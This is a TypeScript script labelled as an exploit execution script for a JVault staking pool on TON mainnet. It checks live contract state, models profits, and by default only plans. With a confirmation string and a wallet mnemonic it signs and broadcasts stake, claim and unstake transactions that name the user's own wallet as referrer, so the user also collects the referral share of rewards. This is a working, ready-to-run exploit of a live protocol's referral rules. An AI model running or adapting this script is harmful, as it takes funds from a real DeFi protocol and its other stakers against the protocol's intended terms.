/* EX-283 JVault self-referral execution script (TON mainnet).
 * Default: DRY-RUN preflight/plan only (HTTP reads only); no signing, no sends.
 * Broadcast requires BOTH CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX283_GO and TON_MNEMONIC (24 words) in env,
 * plus PHASE=stake|claim|unstake. Never logs keys/mnemonics.
 * WARNING: this is an economic GO only because the live SEN reward stream dwarfs pool TVL; the
 * exploit-attributable increment from self-referral alone is only ~$3.90 gross < $5. Read REPORT.md.
 */
import * as fs from 'fs';
import * as path from 'path';
import { Address, beginCell, Cell, contractAddress, toNano } from '@ton/core';

const API_BASE = (process.env.TON_API_URL || 'https://tonapi.io/v2').replace(/\/$/, '');
const RPC_TONCLIENT = process.env.TON_RPC_URL || 'https://toncenter.com/api/v2/jsonRPC';
const CONFIRM = 'YES_I_UNDERSTAND_EX283_GO';
const POOL = Address.parse('EQBrVXHv6utS_Of5gIvSl-8RRXF_CXc052Bx61RbP9SSTVCd');
const SEN_MINTER = Address.parse('EQA7MUqI2jT7y9_SiVJu3IMFmsMme0zLojFxLET3CzOqXzaA');
const POOL_REWARD_WALLET = Address.parse('EQDBMypC7KEXJTiNAYjEEEd0z_BNoLCcHEC6is0JaXGuyjSF');
const REF_FIXTURE = Address.parse('EQCoKuGCu6bh8AK1l67iGxqQhDrxplzycWK6cEZHjxkq1ghE');
const STON_POOL = Address.parse('EQC5nAIZ8ymDEwITWbdEB8P4aLMAZugbnI9i_YZg7opOA7dk');
const LOCK_PERIOD = 2592000;
const EXPECTED_POOL_CODE_HASH = '272fb30783d3d916c9934543b9e0454b8c66c766908fb863b97b9ea769d8b629';
const EXPECTED_REF_CODE_HASH = '0f79b3d9731534f59b2e4a8845ccdc60653de25b2b3e7539c99864ef982bf59e';
const TON_USD = 0.678524196;

function log(...a: any[]) { console.log(...a); }
function fmt(x: bigint, decimals = 9): string { return (Number(x) / 10 ** decimals).toFixed(6); }
function hexToBigInt(hex: string): bigint { return BigInt(hex); }
function stackVal(item: any): string { return item.num ?? item.value ?? item.cell; }
function cellFromStack(item: any): Cell {
  const v = stackVal(item);
  if (/^[0-9a-fA-F]+$/.test(v) && v.length % 2 === 0) return Cell.fromBoc(Buffer.from(v, 'hex'))[0];
  return Cell.fromBase64(v);
}
function stackInt(item: any): bigint {
  if (item.type !== 'num') throw new Error('expected num stack, got ' + item.type);
  return hexToBigInt(stackVal(item));
}
async function apiGet(p: string): Promise<any> {
  const r = await fetch(`${API_BASE}${p}`, { headers: { 'user-agent': 'ex283-preflight/1.0' } });
  const text = await r.text();
  let j: any; try { j = JSON.parse(text); } catch { throw new Error(`HTTP ${r.status}: ${text.slice(0,200)}`); }
  if (!r.ok || j.error) throw new Error(`HTTP ${r.status}: ${text.slice(0,300)}`);
  return j;
}
async function accountInfo(addr: Address): Promise<any> {
  return apiGet(`/blockchain/accounts/${addr.toString()}`);
}
async function codeHash(addr: Address): Promise<string> {
  const a = await accountInfo(addr);
  if (!a || a.status !== 'active' || !a.code) throw new Error(`account not active/no code: ${addr.toString()}`);
  return Cell.fromBoc(Buffer.from(a.code, 'hex'))[0].hash().toString('hex');
}
async function runGet(addr: Address, method: string): Promise<any[]> {
  const j = await apiGet(`/blockchain/accounts/${addr.toString()}/methods/${method}`);
  if (j.exit_code !== 0) throw new Error(`runGetMethod ${method} exit ${j.exit_code}`);
  return j.stack || [];
}
function sliceArg(addr: Address) { return { type: 'slice', value: beginCell().storeAddress(addr).endCell().toBoc().toString('base64') }; }
function numArg(n: number | bigint) { return { type: 'num', value: '0x' + n.toString(16) }; }

async function main() {
  const poolCodeHash = await codeHash(POOL);
  const refCodeHash = await codeHash(REF_FIXTURE);
  if (poolCodeHash !== EXPECTED_POOL_CODE_HASH) throw new Error(`ABORT: pool code hash changed ${poolCodeHash}`);
  if (refCodeHash !== EXPECTED_REF_CODE_HASH) throw new Error(`ABORT: referrer code hash changed ${refCodeHash}`);
  const st = await runGet(POOL, 'get_storage_data');
  const poolId = stackInt(st[1]);
  const tvlRaw = stackInt(st[6]);
  const tvlW = stackInt(st[7]);
  const minDep = stackInt(st[8]);
  const maxDep = stackInt(st[9]);
  const rewardJettonsCount = stackInt(st[11]);
  const rewardsDepositsCount = stackInt(st[12]);
  const whitelist = st[14];
  const unstakeFee = stackInt(st[15]);
  const rewardsCommission = stackInt(st[17]);
  const version = stackInt(st[18]);
  if (poolId !== 256n || version !== 17n) throw new Error(`ABORT: pool id/version changed ${poolId}/${version}`);
  if (whitelist && whitelist.type !== 'null') throw new Error('ABORT: pool has a whitelist');
  if (rewardsCommission !== 200n) throw new Error(`ABORT: rewards commission changed ${rewardsCommission}`);

  const sr = await fetch(`https://jvault.xyz/api/v1/staking/pools/${POOL.toString()}/reward-streams`).then(r => r.json()) as any;
  const stream = sr.reward_streams?.[0];
  if (!stream || stream.status !== 'active') throw new Error('ABORT: no active SEN reward stream');
  const remaining = BigInt(stream.remaining_rewards);
  const endTs = Number(stream.end_time);
  const speedPerDay = Number(stream.distribution_speed_per_day) / 1e9;
  const remainingDays = Number(remaining) / 1e9 / speedPerDay;
  const sprMeta = await fetch('https://coins.llama.fi/prices/current/coingecko:the-open-network,coingecko:ethereum').then(r => r.json());
  const tonUsd = sprMeta.coins?.['coingecko:the-open-network']?.price || TON_USD;

  const rwStack = await runGet(POOL_REWARD_WALLET, 'get_wallet_data');
  const rewardWalletBal = stackInt(rwStack[0]);
  if (rewardWalletBal < remaining) throw new Error(`ABORT: reward wallet ${fmt(rewardWalletBal)} SEN < remaining stream ${fmt(remaining)}`);

  const sp = await fetch(`https://api.ston.fi/v1/pools/${STON_POOL.toString()}`).then(r => r.json()) as any;
  const p = sp.pool;
  const T0 = Number(p.reserve0) / 1e9, S0 = Number(p.reserve1) / 1e9;
  const price = T0 / S0;
  const tvl = Number(tvlRaw) / 1e9;
  const W = Number(process.env.STAKE_SEN || '65');
  if (!(W > 0) || W * 1e9 > Number(tvlRaw) + 1) { /* buying from STON pool only requires W<S0 */ }
  if (W >= S0 * 0.99) throw new Error('ABORT: W too large relative to STON.fi SEN reserve');
  const buyNet = T0 * W / (S0 - W);
  const costTon = buyNet / 0.997;
  const T1 = T0 + buyNet, S1 = S0 - W;
  const share = 1.2 * W / (tvl + 1.2 * W);
  const rewards = remainingDays * speedPerDay * share;
  const principalReturn = 0.9 * W; // instant unstake 10% commission; 0.3 TON fee included in $1 fixed budget
  const sellNet = (principalReturn + rewards) * 0.997;
  const outTon = sellNet * T1 / (S1 + sellNet);
  const grossUsd = (outTon - costTon) * tonUsd;
  const netUsd = grossUsd - 1.0;
  const extraShareDiff = (share - W / (tvl + W)) * remainingDays * speedPerDay;
  const rewardsH = remainingDays * speedPerDay * (W / (tvl + W));
  const sellNetH = (principalReturn + rewardsH) * 0.997;
  const outTonH = sellNetH * T1 / (S1 + sellNetH);
  const extraRealizedUsd = (outTon - outTonH) * tonUsd;

  log('=== EX-283 JVault self-referral preflight (DRY-RUN unless confirmed+key) ===');
  log(`pool=${POOL.toString()} codeHash=${poolCodeHash} version=${version} tvl=${tvl} SEN weighted=${Number(tvlW)/1e9} SEN minDeposit=${minDep} maxDeposit=${maxDep}`);
  log(`streams=${rewardJettonsCount}/${rewardsDepositsCount} rewardWallet=${fmt(rewardWalletBal)} SEN remaining=${Number(remaining)/1e9} SEN speed=${speedPerDay}/day end=${new Date(endTs*1000).toISOString()} remainingDays=${remainingDays.toFixed(4)}`);
  log(`STON.fi pool=${STON_POOL.toString()} reserves TON=${T0} SEN=${S0} spot=${price.toFixed(6)} TON/SEN fee=0.30%`);
  log(`PLAN: stake W=${W} SEN lock=30d (multiplier=1x, deposit fee 0) with self-referrer; cost~${costTon.toFixed(3)} TON (~$${(costTon*tonUsd).toFixed(2)}); expected total rewards~${rewards.toFixed(2)} SEN; instant unstake ${principalReturn.toFixed(2)} SEN (10% penalty); exit~${outTon.toFixed(3)} TON; gross~$${grossUsd.toFixed(2)}; net after conservative $1.00 gas/bridge~$${netUsd.toFixed(2)}; exploit-attributable incremental extra=${extraShareDiff.toFixed(2)} SEN nominal, realizable differential ~$${extraRealizedUsd.toFixed(2)} (<$5); maturity=${new Date(endTs*1000).toISOString()}`);
  log(`TON_USD=${tonUsd}; expected fixed cost budget $1.00 covers 0.5 TON gas + 0.3 TON instant unstake fee + USDT0/bridge/L1 gas; SEN 0.30% pool fee/impact embedded in AMM math`);

  let owner: Address;
  if (process.env.TON_OWNER_ADDRESS) owner = Address.parse(process.env.TON_OWNER_ADDRESS);
  else if (process.env.TON_MNEMONIC) {
    const { mnemonicToPrivateKey } = await import('@ton/crypto');
    const { WalletContractV4 } = await import('@ton/ton');
    const kp = await mnemonicToPrivateKey(process.env.TON_MNEMONIC.trim().split(/\s+/));
    owner = WalletContractV4.create({ workchain: 0, publicKey: kp.publicKey }).address;
  } else {
    owner = POOL;
    log('NOTE: no TON_MNEMONIC/TON_OWNER_ADDRESS; dry-run uses placeholder owner. Set your TON address for exact stake_wallet/referrer planning.');
  }
  const refCode = Cell.fromBase64(fs.readFileSync(path.join(__dirname, 'referrer_code.b64'), 'utf8').trim());
  const refAddr = contractAddress(0, { code: refCode, data: beginCell().storeAddress(owner).endCell() });
  const stakeWalletCode = cellFromStack(st[4]);
  const stakeWalletAddr = contractAddress(0, {
    code: stakeWalletCode,
    data: beginCell().storeAddress(POOL).storeAddress(SEN_MINTER).storeAddress(owner)
      .storeRef(beginCell().storeUint(LOCK_PERIOD, 32).storeUint(1, 19).endCell()).endCell(),
  });
  const stakeWalletStr = stakeWalletAddr.toString();
  const senWallet = '(derived at broadcast from SEN minter)';
  let refOk = false, refShare = 0;
  try {
    const refState = await accountInfo(refAddr);
    if (refState && refState.status === 'active') {
      const rst = await runGet(refAddr, 'get_storage_data');
      refShare = Number(stackInt(rst[1]));
      refOk = refShare === 2000;
    }
  } catch (e) { /* not deployed */ }
  log(`owner=${owner.toString()} SEN_jetton_wallet=${senWallet.toString()} stake_wallet=${stakeWalletStr} referrer_wallet=${refAddr.toString()} ref_initialized=${refOk} revenue_share=${refShare}bps`);
  if (!refOk) log('PREREQUISITE: deploy referrer wallet via https://jvault.xyz/staking/v2/profile -> Deploy referrer wallet (~0.1 TON gas, backend-signed SET_DATA), then rerun.');

  const confirm = process.env.CONFIRM_BROADCAST || '';
  if (confirm !== CONFIRM || !process.env.TON_MNEMONIC) {
    log('DRY_RUN COMPLETE: no transaction signed/sent. Set CONFIRM_BROADCAST=' + CONFIRM + ' and TON_MNEMONIC env, plus PHASE=stake|claim|unstake, to broadcast.');
    return;
  }
  const phase = process.env.PHASE || '';
  if (!['stake', 'claim', 'unstake'].includes(phase)) throw new Error('ABORT: set PHASE=stake|claim|unstake');
  if (!refOk) throw new Error('ABORT: referrer wallet not initialized at derived address');
  if (W * 1e9 < Number(minDep) || W * 1e9 > Number(maxDep)) throw new Error('ABORT: W outside min/max deposit');

  // Broadcast path: uses @ton/ton TonClient (provide TON_RPC_URL = keyed/private endpoint if public is rate-limited)
  const { TonClient, WalletContractV4 } = await import('@ton/ton');
  const { mnemonicToPrivateKey } = await import('@ton/crypto');
  const { StakingPool } = await import('./wrappers/StakingPool');
  const { StakeWallet } = await import('./wrappers/StakeWallet');
  const { ReferrerWallet } = await import('./wrappers/ReferrerWallet');
  const { JettonWallet } = await import('./wrappers/JettonWallet');
  const { Dictionary } = await import('@ton/core');
  const client = new TonClient({ endpoint: RPC_TONCLIENT });
  const kp = await mnemonicToPrivateKey(process.env.TON_MNEMONIC.trim().split(/\s+/));
  const wallet = client.open(WalletContractV4.create({ workchain: 0, publicKey: kp.publicKey }));
  const sender = wallet.sender(kp.secretKey);
  const rewardsToClaim = Dictionary.empty(Dictionary.Keys.Address(), Dictionary.Values.Bool());
  rewardsToClaim.set(POOL_REWARD_WALLET, true);
  const ownerAddr = wallet.address;
  const senRes = await client.runMethod(SEN_MINTER, 'get_wallet_address', [{ type: 'slice', cell: beginCell().storeAddress(ownerAddr).endCell() }]);
  const senWalletAddr = senRes.stack.readAddress();

  if (phase === 'stake') {
    const amount = toNano(String(W));
    const sen = client.open(JettonWallet.createFromAddress(senWalletAddr));
    const balRes = await client.runMethod(senWalletAddr, 'get_wallet_data', []);
    const bal = balRes.stack.readBigNumber();
    log(`SEN wallet balance=${fmt(bal)} SEN; staking ${W} SEN to pool with referrer=${ownerAddr.toString()}`);
    if (bal < amount) throw new Error('ABORT: insufficient SEN balance');
    const payload = StakingPool.stakePayload(LOCK_PERIOD, ownerAddr);
    await sen.sendTransfer(sender, amount, POOL, ownerAddr, toNano('0.4'), payload);
    log('BROADCASTED stake: SEN jetton transfer to staking pool with self-referral payload (30d lock, 2000 bps).');
  } else if (phase === 'claim') {
    const swAddrStr = stakeWalletStr;
    if (!swAddrStr || swAddrStr === 'null') throw new Error('ABORT: no stake wallet');
    const sw = client.open(StakeWallet.createFromAddress(Address.parse(swAddrStr)));
    await sw.sendClaimRewards(sender, rewardsToClaim);
    const rw = client.open(ReferrerWallet.createFromAddress(refAddr));
    const jets = Dictionary.empty(Dictionary.Keys.Uint(32), Dictionary.Values.Dictionary(Dictionary.Keys.Address(), Dictionary.Values.Bool())) as any;
    jets.set(256, rewardsToClaim);
    await rw.sendClaimRewards(sender, jets);
    log('BROADCASTED claim: stake wallet + referrer wallet rewards; SEN arrives in owner jetton wallet.');
  } else if (phase === 'unstake') {
    if (!stakeWalletStr || stakeWalletStr === 'null') throw new Error('ABORT: no stake wallet');
    const sw = client.open(StakeWallet.createFromAddress(Address.parse(stakeWalletStr)));
    const cfg = await sw.getStorageData();
    const amount = cfg.jettonBalance;
    if (amount <= 0n) throw new Error('ABORT: no staked jetton balance');
    log(`instant unstake ${fmt(amount)} SEN (10% commission + 0.3 TON unstake fee)`);
    await sw.sendUnstakeJettons(sender, amount, true, toNano('0.3'));
    log('BROADCASTED instant unstake (UNSTAKE_JETTONS force=true).');
  }
}
main().catch(e => { console.error(String(e?.message || e)); process.exit(1); });
